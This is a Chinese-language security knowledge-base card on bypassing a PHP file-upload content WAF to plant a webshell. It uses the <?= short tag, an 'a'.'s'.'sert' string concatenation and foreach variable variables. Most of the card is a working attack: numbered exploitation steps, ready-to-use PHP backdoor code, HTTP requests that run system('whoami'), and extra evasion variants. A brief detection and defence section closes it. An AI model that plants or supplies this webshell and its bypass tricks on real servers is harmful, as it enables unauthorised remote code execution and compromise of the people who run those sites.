---
id: web-generic-file-upload-php-shorttag-assert-foreach-content-waf-bypass
title: 上传内容检测拦截 <?php 后的 PHP5 后门构造：<?= 短标签探测 + assert 拼接 + foreach 变量变量伪全局
type: scenario
domain: web
path: web/generic/file-upload
technique: php-upload-content-waf-shorttag-assert-variable-variable-bypass
tags:
- php
- file-upload
- waf-bypass
- webshell
- assert
- short-tag
- variable-variable
- php5
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V987
  verified_at: '2026-11-21T02:02:32+08:00'
  notes: 已对照原文与截图核对：短标签 phpinfo 放行、PHP 5.6.31、assert 字符串拼接、foreach 变量变量伪全局与原文一致；完整后门代码为按语义还原，未复现
url: /docs/web/generic/file-upload/web-generic-file-upload-php-shorttag-assert-foreach-content-waf-bypass/
draft: false
kb_aliases:
- 短标签绕过上传内容检测
- <?=phpinfo()?>
- assert 字符串拼接绕过 WAF
- foreach 伪全局
- $_GET 被拦改用 foreach
- 上传内容检测绕过
---

## 一句话结论

上传点后缀校验被绕过之后，内容层 WAF 还会拦 `<?php`、`assert`、`$_GET['x']` 这类特征；原文用 `<?=phpinfo()?>` 短标签确认放行并指纹到 PHP 5.6.31，再以 `'a'.'s'.'sert'` 在运行时拼出函数名、用 `foreach ($_GET as $key=>$value){ $$key=$value; }` 制造伪全局（源码只出现 `$_GET`），最后 `$a($key)` 以变量函数执行 assert，落地一个不含完整敏感特征的 PHP 后门。

## 原理

- **短标签绕过开标签规则**：很多内容检测只匹配 `<?php`；`<?=` 是 PHP 5.4+ 恒可用的 echo 短标签，语义等价于 `<?php echo`，请求/文件文本中不出现 `<?php`，`<?=phpinfo()?>` 即可通过并执行，同时 phpinfo 回显版本用于确认 PHP 5.6.31。
- **PHP5 的 assert 字符串求值**：PHP 5 中 `assert('phpinfo();')` 会把字符串当 PHP 代码求值（PHP 7.2 弃用、8.0 移除），是 eval 之外最常用的代码执行 sink；把函数名写成 `'a'.'s'.'sert'`，文件里不存在完整的 `assert` 关键字，WAF 的字符串规则匹配不到，运行时才拼接成函数名。
- **变量变量制造伪全局**：WAF 规则通常拦 `$_GET['…']`/`$_POST['…']` 这种“超全局 + 下标”形态，但放行单独的 `$_GET`。`foreach ($_GET as $key=>$value){ $$key=$value; }` 源码中没有任何超全局下标访问，变量变量在运行时按参数名创建变量。
- **`$a($key)` 为什么等价于 `assert($_GET['key'])`**：请求参数名取 `key` 时，循环第一轮 `$key='key'`、`$value=代码`；`$$key` 即 `${'key'}`，实际赋值的正是 `$key` 变量本身，于是 `$key` 被覆盖为代码字符串；循环结束后 `$a($key)` 就是 `assert(代码)`。（原文表述为“伪全局，最后 $key 相当于 $_GET['key']”，此处按代码语义还原。）
- 这套组合的价值在于：每一步只针对 WAF 当前拦的那一种特征做最小变形，其余结构保持不变，可在“上传—访问验证”的循环里逐步逼近可用后门；文章称“删到他不拦截为止”的 FUZZ 思路即此。

## 触发条件

- 已能让文件上传落地并被 PHP 解析执行（原文在进入后台后遇到任意文件上传点；后缀绕过可搭配前端校验抓包改后缀或 filename 解析差异）。
- 内容检测为字符串/正则黑名单，拦截 `<?php`、`assert` 等关键字，但不拦 `<?=`、字符串拼接与变量变量。
- PHP 5.x（assert 字符串求值；`<?=` 自 5.4 起恒可用），原文环境为 PHP 5.6.31。
- 请求参数名可自定义（原文用 `key`），且 `$_GET` 本身未被整体禁用/拦截。

## 利用步骤

1. 正常上传一张图片，Burp 抓包把 `filename` 改为 `.php`（前端只校验后缀时直接绕过；若 WAF 检查 filename，可配合 filename 换行等解析差异，见关联卡），确认文件能落地为 PHP。
2. 内容先放 `<?php phpinfo();?>`：被内容检测拦截；换成 `<?=phpinfo()?>` 后上传成功，访问文件看到 phpinfo，确认短标签放行且版本为 PHP 5.6.31。
3. 构造后门（原文只给了 foreach 与调用片段，完整代码为按语义还原）：

```php
<?php
$a = 'a'.'s'.'sert';
foreach ($_GET as $key => $value) {
    $$key = $value;
}
$a($key);
```

4. 访问 `shell.php?key=phpinfo();` 验证执行；之后执行命令，如 `shell.php?key=system('whoami');`。
5. 若 `assert` 拼接或 `foreach` 仍被拦，继续按“删到不拦为止”的 FUZZ 思路换承载体：`$_POST`/`$_REQUEST`/`$HTTP_RAW_POST_DATA` 替代 `$_GET`，或用 `chr()`、`base64_decode` 等构造函数名。

## PoC

```php
<?php
$a='a'.'s'.'sert';
foreach ($_GET as $key=>$value){
    $$key=$value;
}
$a($key);
```

```http
GET /upload/shell.php?key=phpinfo(); HTTP/1.1
GET /upload/shell.php?key=system('whoami'); HTTP/1.1
```

被拦的对照 payload：

```php
<?php phpinfo(); ?>        // 内容检测拦截 <?php
<?php assert($_GET['a']);?> // 拦截 assert 与 $_GET['...']
```

原文截图：`Content-Disposition: form-data; name="Filedata"; filename="1.php"` 上传成功；访问得到 `PHP Version 5.6.31` 页面；最终作者称 shell 到手。

## 变体与关联

- 后缀/文件名层绕过（本卡前置）：[[web-generic-file-upload-filename-newline-chunked-suffix-waf-bypass]]（filename 内嵌换行 + chunked）、[[web-generic-file-upload-filename-trailing-slash-waf-extension-bypass]] 等同族 filename 解析差异卡；原文是“上传 jpg 后抓包改后缀 + 换行绕过”，属已有卡覆盖的技术。
- 同类“函数名重建 + 可变变量取参”家族（但针对静态查杀，不是上传内容 WAF）：[[web-php-rce-webshell-reflection-class-constant-function-name-evasion]]（反射常量拼 assert、`foreach ($$req)` + `$fn($v)`）、[[web-php-rce-webshell-railfence-function-name-helper-post]]（栅栏加密字符表还原函数名）、[[web-php-rce-webshell-eval-assert-argument-padding-substr-evasion]]（注释/冗余填充绕 D盾）。
- 同属运行时 WAF 关键字绕过的 PHP 后门：[[web-php-rce-general-log-script-language-tag-concat-waf-bypass]]（`<script language="php">` + `"as"."sert"` 拼接）。
- 边界：PHP 7.2+ assert 不再对字符串求值 → 改用 `system`/`call_user_func` 等真实函数；`<?=` 在 PHP 5.4+ 总是可用，但若 WAF 也拦 `<?=` 则需换 `<script language="php">`（PHP5）或从无标签文件包含；RASP/disable_functions 会在运行时拦下最终函数。

## 检测与防御

- 内容检测：先解码/归一化（去注释、还原字符串拼接常量、识别 `<?=`、`<%`、`<script language=php>`），再检测 `assert(`、`$a($`、`$$`、`foreach` 遍历超全局等组合，而不是只匹配 `<?php`/`assert` 字面量。
- 运行时：升级 PHP 7+/8 使 assert 不再求值字符串；`disable_functions` 禁用 assert/系统函数；部署 RASP 监控变量函数调用。
- 上传：上传目录禁止脚本解析（独立域名/对象存储），白名单校验后缀+内容重编码图片，服务端生成随机文件名。
- 检测：上传文件出现 `<?=`、`$$`、`$a($`、`foreach($_GET` 等特征；访问新落地的 .php 文件且参数名异常（如 `key=`）时告警。
